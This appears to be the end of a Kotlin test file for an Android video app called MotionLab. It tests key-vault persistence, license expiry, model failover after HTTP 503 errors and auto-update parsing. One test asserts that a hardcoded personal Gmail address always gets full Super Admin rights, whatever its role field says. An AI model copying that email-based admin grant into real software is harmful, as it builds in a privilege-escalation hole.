    val rawSecret = "fm_live_permanent_secret_99887766"

    // 1. Store key once
    assertTrue(keyVault.storeKey(vaultId, rawSecret, "FreeModel Permanent"))
    assertTrue(keyVault.hasKey(vaultId))
    assertEquals(rawSecret, keyVault.getKey(vaultId))

    // 2. Simulate app restart (brand new SecureKeyVault instance)
    val restartedVault = SecureKeyVault(context)
    assertTrue("Key must survive app restart", restartedVault.hasKey(vaultId))
    assertEquals(rawSecret, restartedVault.getKey(vaultId))

    // 3. Simulate OEM AndroidKeyStore / primary SharedPreferences wipe -> must auto-recover from durable encrypted mirror!
    context.getSharedPreferences("motionlab_encrypted_vault_v1", android.content.Context.MODE_PRIVATE)
      .edit().clear().commit()
    val recoveredVault = SecureKeyVault(context)
    assertTrue("Key must auto-recover from encrypted durable mirror", recoveredVault.hasKey(vaultId))
    assertEquals(rawSecret, recoveredVault.getKey(vaultId))

    // 4. Custom Voice Provider & MCP Server persist across registry restart
    val registry1 = ActiveAiProviderRegistry(context, recoveredVault)
    val customVoice = VoiceProviderConfig(
      id = "voice_custom_persist",
      name = "My Permanent Voice API",
      type = VoiceProviderType.CUSTOM,
      baseUrl = "https://voice.example.com",
      endpointPath = "/v1/tts",
      authMethod = AuthMethod.BEARER_TOKEN,
      vaultKeyId = vaultId
    )
    registry1.saveVoiceProviders(listOf(customVoice))
    val mcpServer = McpServerConfig(
      id = "mcp_persist_1",
      name = "Studio MCP",
      serverUrl = "https://mcp.example.com/rpc",
      authMethod = AuthMethod.BEARER_TOKEN,
      vaultKeyId = vaultId
    )
    registry1.saveMcpServers(listOf(mcpServer))

    val registry2 = ActiveAiProviderRegistry(context, SecureKeyVault(context))
    val loadedVoice = registry2.loadVoiceProviders(emptyList()).firstOrNull { it.id == "voice_custom_persist" }
    assertNotNull("Custom Voice provider must survive restart", loadedVoice)
    assertNotEquals(ConnectionStatus.NOT_CONFIGURED, loadedVoice!!.connectionStatus)
    val loadedMcp = registry2.loadMcpServers().firstOrNull { it.id == "mcp_persist_1" }
    assertNotNull("MCP server must survive restart", loadedMcp)
    assertEquals("Studio MCP", loadedMcp!!.name)

    // 5. Explicit user deletion removes key permanently from BOTH primary and durable mirror
    recoveredVault.deleteKey(vaultId)
    val afterDeleteVault = SecureKeyVault(context)
    assertFalse("Deleted key must stay deleted after restart", afterDeleteVault.hasKey(vaultId))
    assertNull(afterDeleteVault.getKey(vaultId))
  }

  @Test
  fun testAdminEmailRecognitionCodeBridgePermissionAndLicenseExpiryRevert() {
    val licenseService = com.example.motionlab.service.LicenseService()

    // 1. Standard/default user has AI_CODE_BRIDGE enabled out-of-the-box (never blocked on AI Code Bridge)
    val standardUser = com.example.motionlab.model.LicenseState()
    assertFalse(standardUser.isAdmin)
    assertTrue(
      "AI Code Bridge must be enabled by default so users can compile code to video",
      licenseService.hasPermission(standardUser, com.example.motionlab.model.FeaturePermission.AI_CODE_BRIDGE)
    )

    // 2. foysalahamad102@gmail.com is recognized as Super Admin with 100% full access to every permission
    val adminUser = com.example.motionlab.model.LicenseState(
      userId = "uid_admin_foysal",
      ownerEmail = "foysalahamad102@gmail.com",
      role = "user" // even if role was initially "user", email makes them admin
    )
    assertTrue("foysalahamad102@gmail.com must be recognized as admin", adminUser.isAdmin)
    val effectiveAdmin = licenseService.evaluateEffectiveState(adminUser)
    assertEquals("admin", effectiveAdmin.role)
    assertEquals(com.example.motionlab.model.LicenseTier.STUDIO_ENTERPRISE, effectiveAdmin.tier)
    com.example.motionlab.model.FeaturePermission.entries.forEach { perm ->
      assertTrue(
        "Admin foysalahamad102@gmail.com must have unrestricted permission: ${perm.name}",
        licenseService.hasPermission(effectiveAdmin, perm)
      )
    }

    // 3. Valid 1-device Pro license remains active before expiry date
    val activeProLicense = com.example.motionlab.model.LicenseState(
      userId = "uid_pro_user",
      ownerEmail = "creator@example.com",
      licenseKey = "MLAB-PRO-1234-5678",
      tier = com.example.motionlab.model.LicenseTier.PRO_CREATOR,
      expiryDate = "2099-12-31",
      maxDevices = 1,
      assignedDeviceId = "dev_12345678",
      activePermissions = com.example.motionlab.model.FeaturePermission.entries.toSet(),
      exportMonthlyLimit = 500
    )
    val effectiveActive = licenseService.evaluateEffectiveState(activeProLicense)
    assertEquals(com.example.motionlab.model.LicenseTier.PRO_CREATOR, effectiveActive.tier)
    assertTrue(licenseService.hasPermission(effectiveActive, com.example.motionlab.model.FeaturePermission.UHD_4K_EXPORT))

    // 4. Expired license automatically reverts to standard Free User
    val expiredProLicense = activeProLicense.copy(expiryDate = "2020-01-01")
    assertTrue(licenseService.isExpired(expiredProLicense.expiryDate))
    val effectiveExpired = licenseService.evaluateEffectiveState(expiredProLicense)
    assertEquals(
      "Expired license must automatically revert to FREE standard user",
      com.example.motionlab.model.LicenseTier.FREE,
      effectiveExpired.tier
    )
    assertFalse(
      "Expired license must lose Pro-only 4K 60fps entitlement",
      licenseService.hasPermission(effectiveExpired, com.example.motionlab.model.FeaturePermission.UHD_4K_EXPORT)
    )
    assertTrue(
      "Reverted standard user still retains core AI Code Bridge access",
      licenseService.hasPermission(effectiveExpired, com.example.motionlab.model.FeaturePermission.AI_CODE_BRIDGE)
    )
  }

  @Test
  fun testFreeModelHttp503AutoRetryModelFailoverAndInAppAutoUpdate() = runBlocking {
    val vaultKey = "vault_freemodel_503_test"
    keyVault.storeKey(vaultKey, "fm_live_test_503_key", "FreeModel 503 Test")
    val jsonMediaType = okhttp3.MediaType.Companion.run { "application/json; charset=utf-8".toMediaType() }

    val attemptedModels = mutableListOf<String>()
    val busyThenFailoverHttp = okhttp3.OkHttpClient.Builder()
      .addInterceptor { chain ->
        val req = chain.request()
        val bodyBuf = okio.Buffer()
        req.body?.writeTo(bodyBuf)
        val reqJson = org.json.JSONObject(bodyBuf.readUtf8())
        val requestedModel = reqJson.optString("model")
        attemptedModels.add(requestedModel)

        if (requestedModel == "claude-haiku-5.5") {
          // Simulate FreeModel claude-haiku-5.5 returning HTTP 503 Busy
          val errJson = """{"error":{"message":"The API is very busy right now. Please retry in a few seconds."}}"""
          okhttp3.Response.Builder()
            .request(req)
            .protocol(okhttp3.Protocol.HTTP_1_1)
            .code(503)
            .message("Service Unavailable")
            .header("Content-Type", "application/json")
            .body(okhttp3.ResponseBody.Companion.run { errJson.toResponseBody(jsonMediaType) })
            .build()
        } else {
          // Backup discovered model on FreeModel succeeds!
          val planJson = """
            {"projectTitle":"বাংলা ডকুমেন্টারি","summary":"সফলভাবে তৈরি","musicMood":"Cinematic","suggestedFilter":"CINEMATIC","scenes":[{"sceneNumber":1,"title":"প্রথম দৃশ্য","visualDescription":"Opening shot","voiceoverScript":"স্বাগতম আমাদের ভিডিওতে।","durationSec":6,"cameraMovement":"Slow Push In","mood":"Dramatic","visualTheme":"MOUNTAIN","headlineText":"স্বাগতম"}]}
          """.trimIndent()
          val chatResp = org.json.JSONObject()
            .put("choices", org.json.JSONArray().put(org.json.JSONObject().put("message", org.json.JSONObject().put("content", planJson))))
            .toString()
          okhttp3.Response.Builder()
            .request(req)
            .protocol(okhttp3.Protocol.HTTP_1_1)
            .code(200)
            .message("OK")
            .header("Content-Type", "application/json")
            .body(okhttp3.ResponseBody.Companion.run { chatResp.toResponseBody(jsonMediaType) })
            .build()
        }
      }
      .build()

    val fastClient = ExternalLlmClient(
      keyVault = keyVault,
      geminiAi = GeminiAiService(),
      httpClient = busyThenFailoverHttp,
      retryBaseDelayMs = 10L,
      maxRetriesPerModel = 1
    )

    val freeModelProvider = ExternalAiProvider(
      id = "prov_freemodel",
      name = "FreeModel",
      protocol = LlmProtocol.OPENAI_COMPATIBLE,
      baseUrl = "https://freemodel.in/v1",
      authMethod = AuthMethod.BEARER_TOKEN,
      vaultKeyId = vaultKey,
      selectedModel = "claude-haiku-5.5",
      discoveredModels = listOf("claude-haiku-5.5", "qwen-2.5-72b-instruct"),
      connectionStatus = ConnectionStatus.CONNECTED,
      enabled = true
    )

    // 1. Verify ExternalLlmClient retries claude-haiku-5.5 on HTTP 503 and automatically fails over to qwen-2.5-72b-instruct
    val chatRes = fastClient.sendChatCompletion(
      provider = freeModelProvider,
      modelId = "claude-haiku-5.5",
      systemPrompt = "Director",
      messages = listOf("user" to "Create storyboard")
    )
    assertTrue("Should succeed via backup model failover after 503", chatRes.success)
    assertEquals("qwen-2.5-72b-instruct", chatRes.resolvedModelId)
    assertTrue("Should have retried claude-haiku-5.5 then rotated to qwen-2.5-72b-instruct", attemptedModels.size >= 3)

    // 2. Verify UnifiedAiService never fails with HTTP 503 even if ALL external models return 503
    val always503Http = okhttp3.OkHttpClient.Builder()
      .addInterceptor { chain ->
        val errJson = """{"error":{"message":"The API is very busy right now."}}"""
        okhttp3.Response.Builder()
          .request(chain.request())
          .protocol(okhttp3.Protocol.HTTP_1_1)
          .code(503)
          .message("Service Unavailable")
          .header("Content-Type", "application/json")
          .body(okhttp3.ResponseBody.Companion.run { errJson.toResponseBody(jsonMediaType) })
          .build()
      }
      .build()
    val always503Client = ExternalLlmClient(keyVault, GeminiAiService(), always503Http, retryBaseDelayMs = 5L, maxRetriesPerModel = 1)
    val registry = ActiveAiProviderRegistry(context, keyVault)
    registry.upsertProvider(freeModelProvider)
    registry.setGlobalDefaultProvider("prov_freemodel")
    val resilientUnifiedAi = UnifiedAiService(GeminiAiService(), always503Client, registry)

    val brief = com.example.motionlab.model.CreativeBrief(
      prompt = "ধৈর্য ধরুন, দোয়া করুন",
      style = "Cinematic Documentary",
      durationSeconds = 15,
      aspectRatio = com.example.motionlab.model.AspectRatio.RATIO_9_16,
      language = "Bengali"
    )
    val resilientPlan = resilientUnifiedAi.generateProductionPlan(brief)
    assertTrue("Autonomous production plan must never fail on 503", resilientPlan.scenes.size >= 3)
    assertTrue(resilientPlan.scenes.first().voiceoverScript.isNotBlank())

    // 3. Verify In-App Auto Update System detects newer version and parses release manifest
    val updateService = AppUpdateService(context)
    val parsedManifest = updateService.parseManifestJsonString(
      """{"versionCode": 99, "versionName": "2.5.0", "channel": "STABLE", "downloadUrl": "https://example.com/motionlab-v2.5.0.apk", "releaseNotes": "Auto-update release", "mandatory": true}"""
    )
    assertNotNull(parsedManifest)
    assertEquals(99, parsedManifest!!.versionCode)
    assertEquals("2.5.0", parsedManifest.versionName)

    updateService.applyDiscoveredRelease(parsedManifest, manualTrigger = false)
    val updateState = updateService.state.value
    assertTrue("Update must be marked available when remote versionCode > installedVersionCode", updateState.isUpdateAvailable)
    assertTrue("Update dialog must trigger automatically", updateState.showUpdateDialog)
    assertEquals("2.5.0", updateState.latestRelease?.versionName)

    keyVault.deleteKey(vaultKey)
  }
}
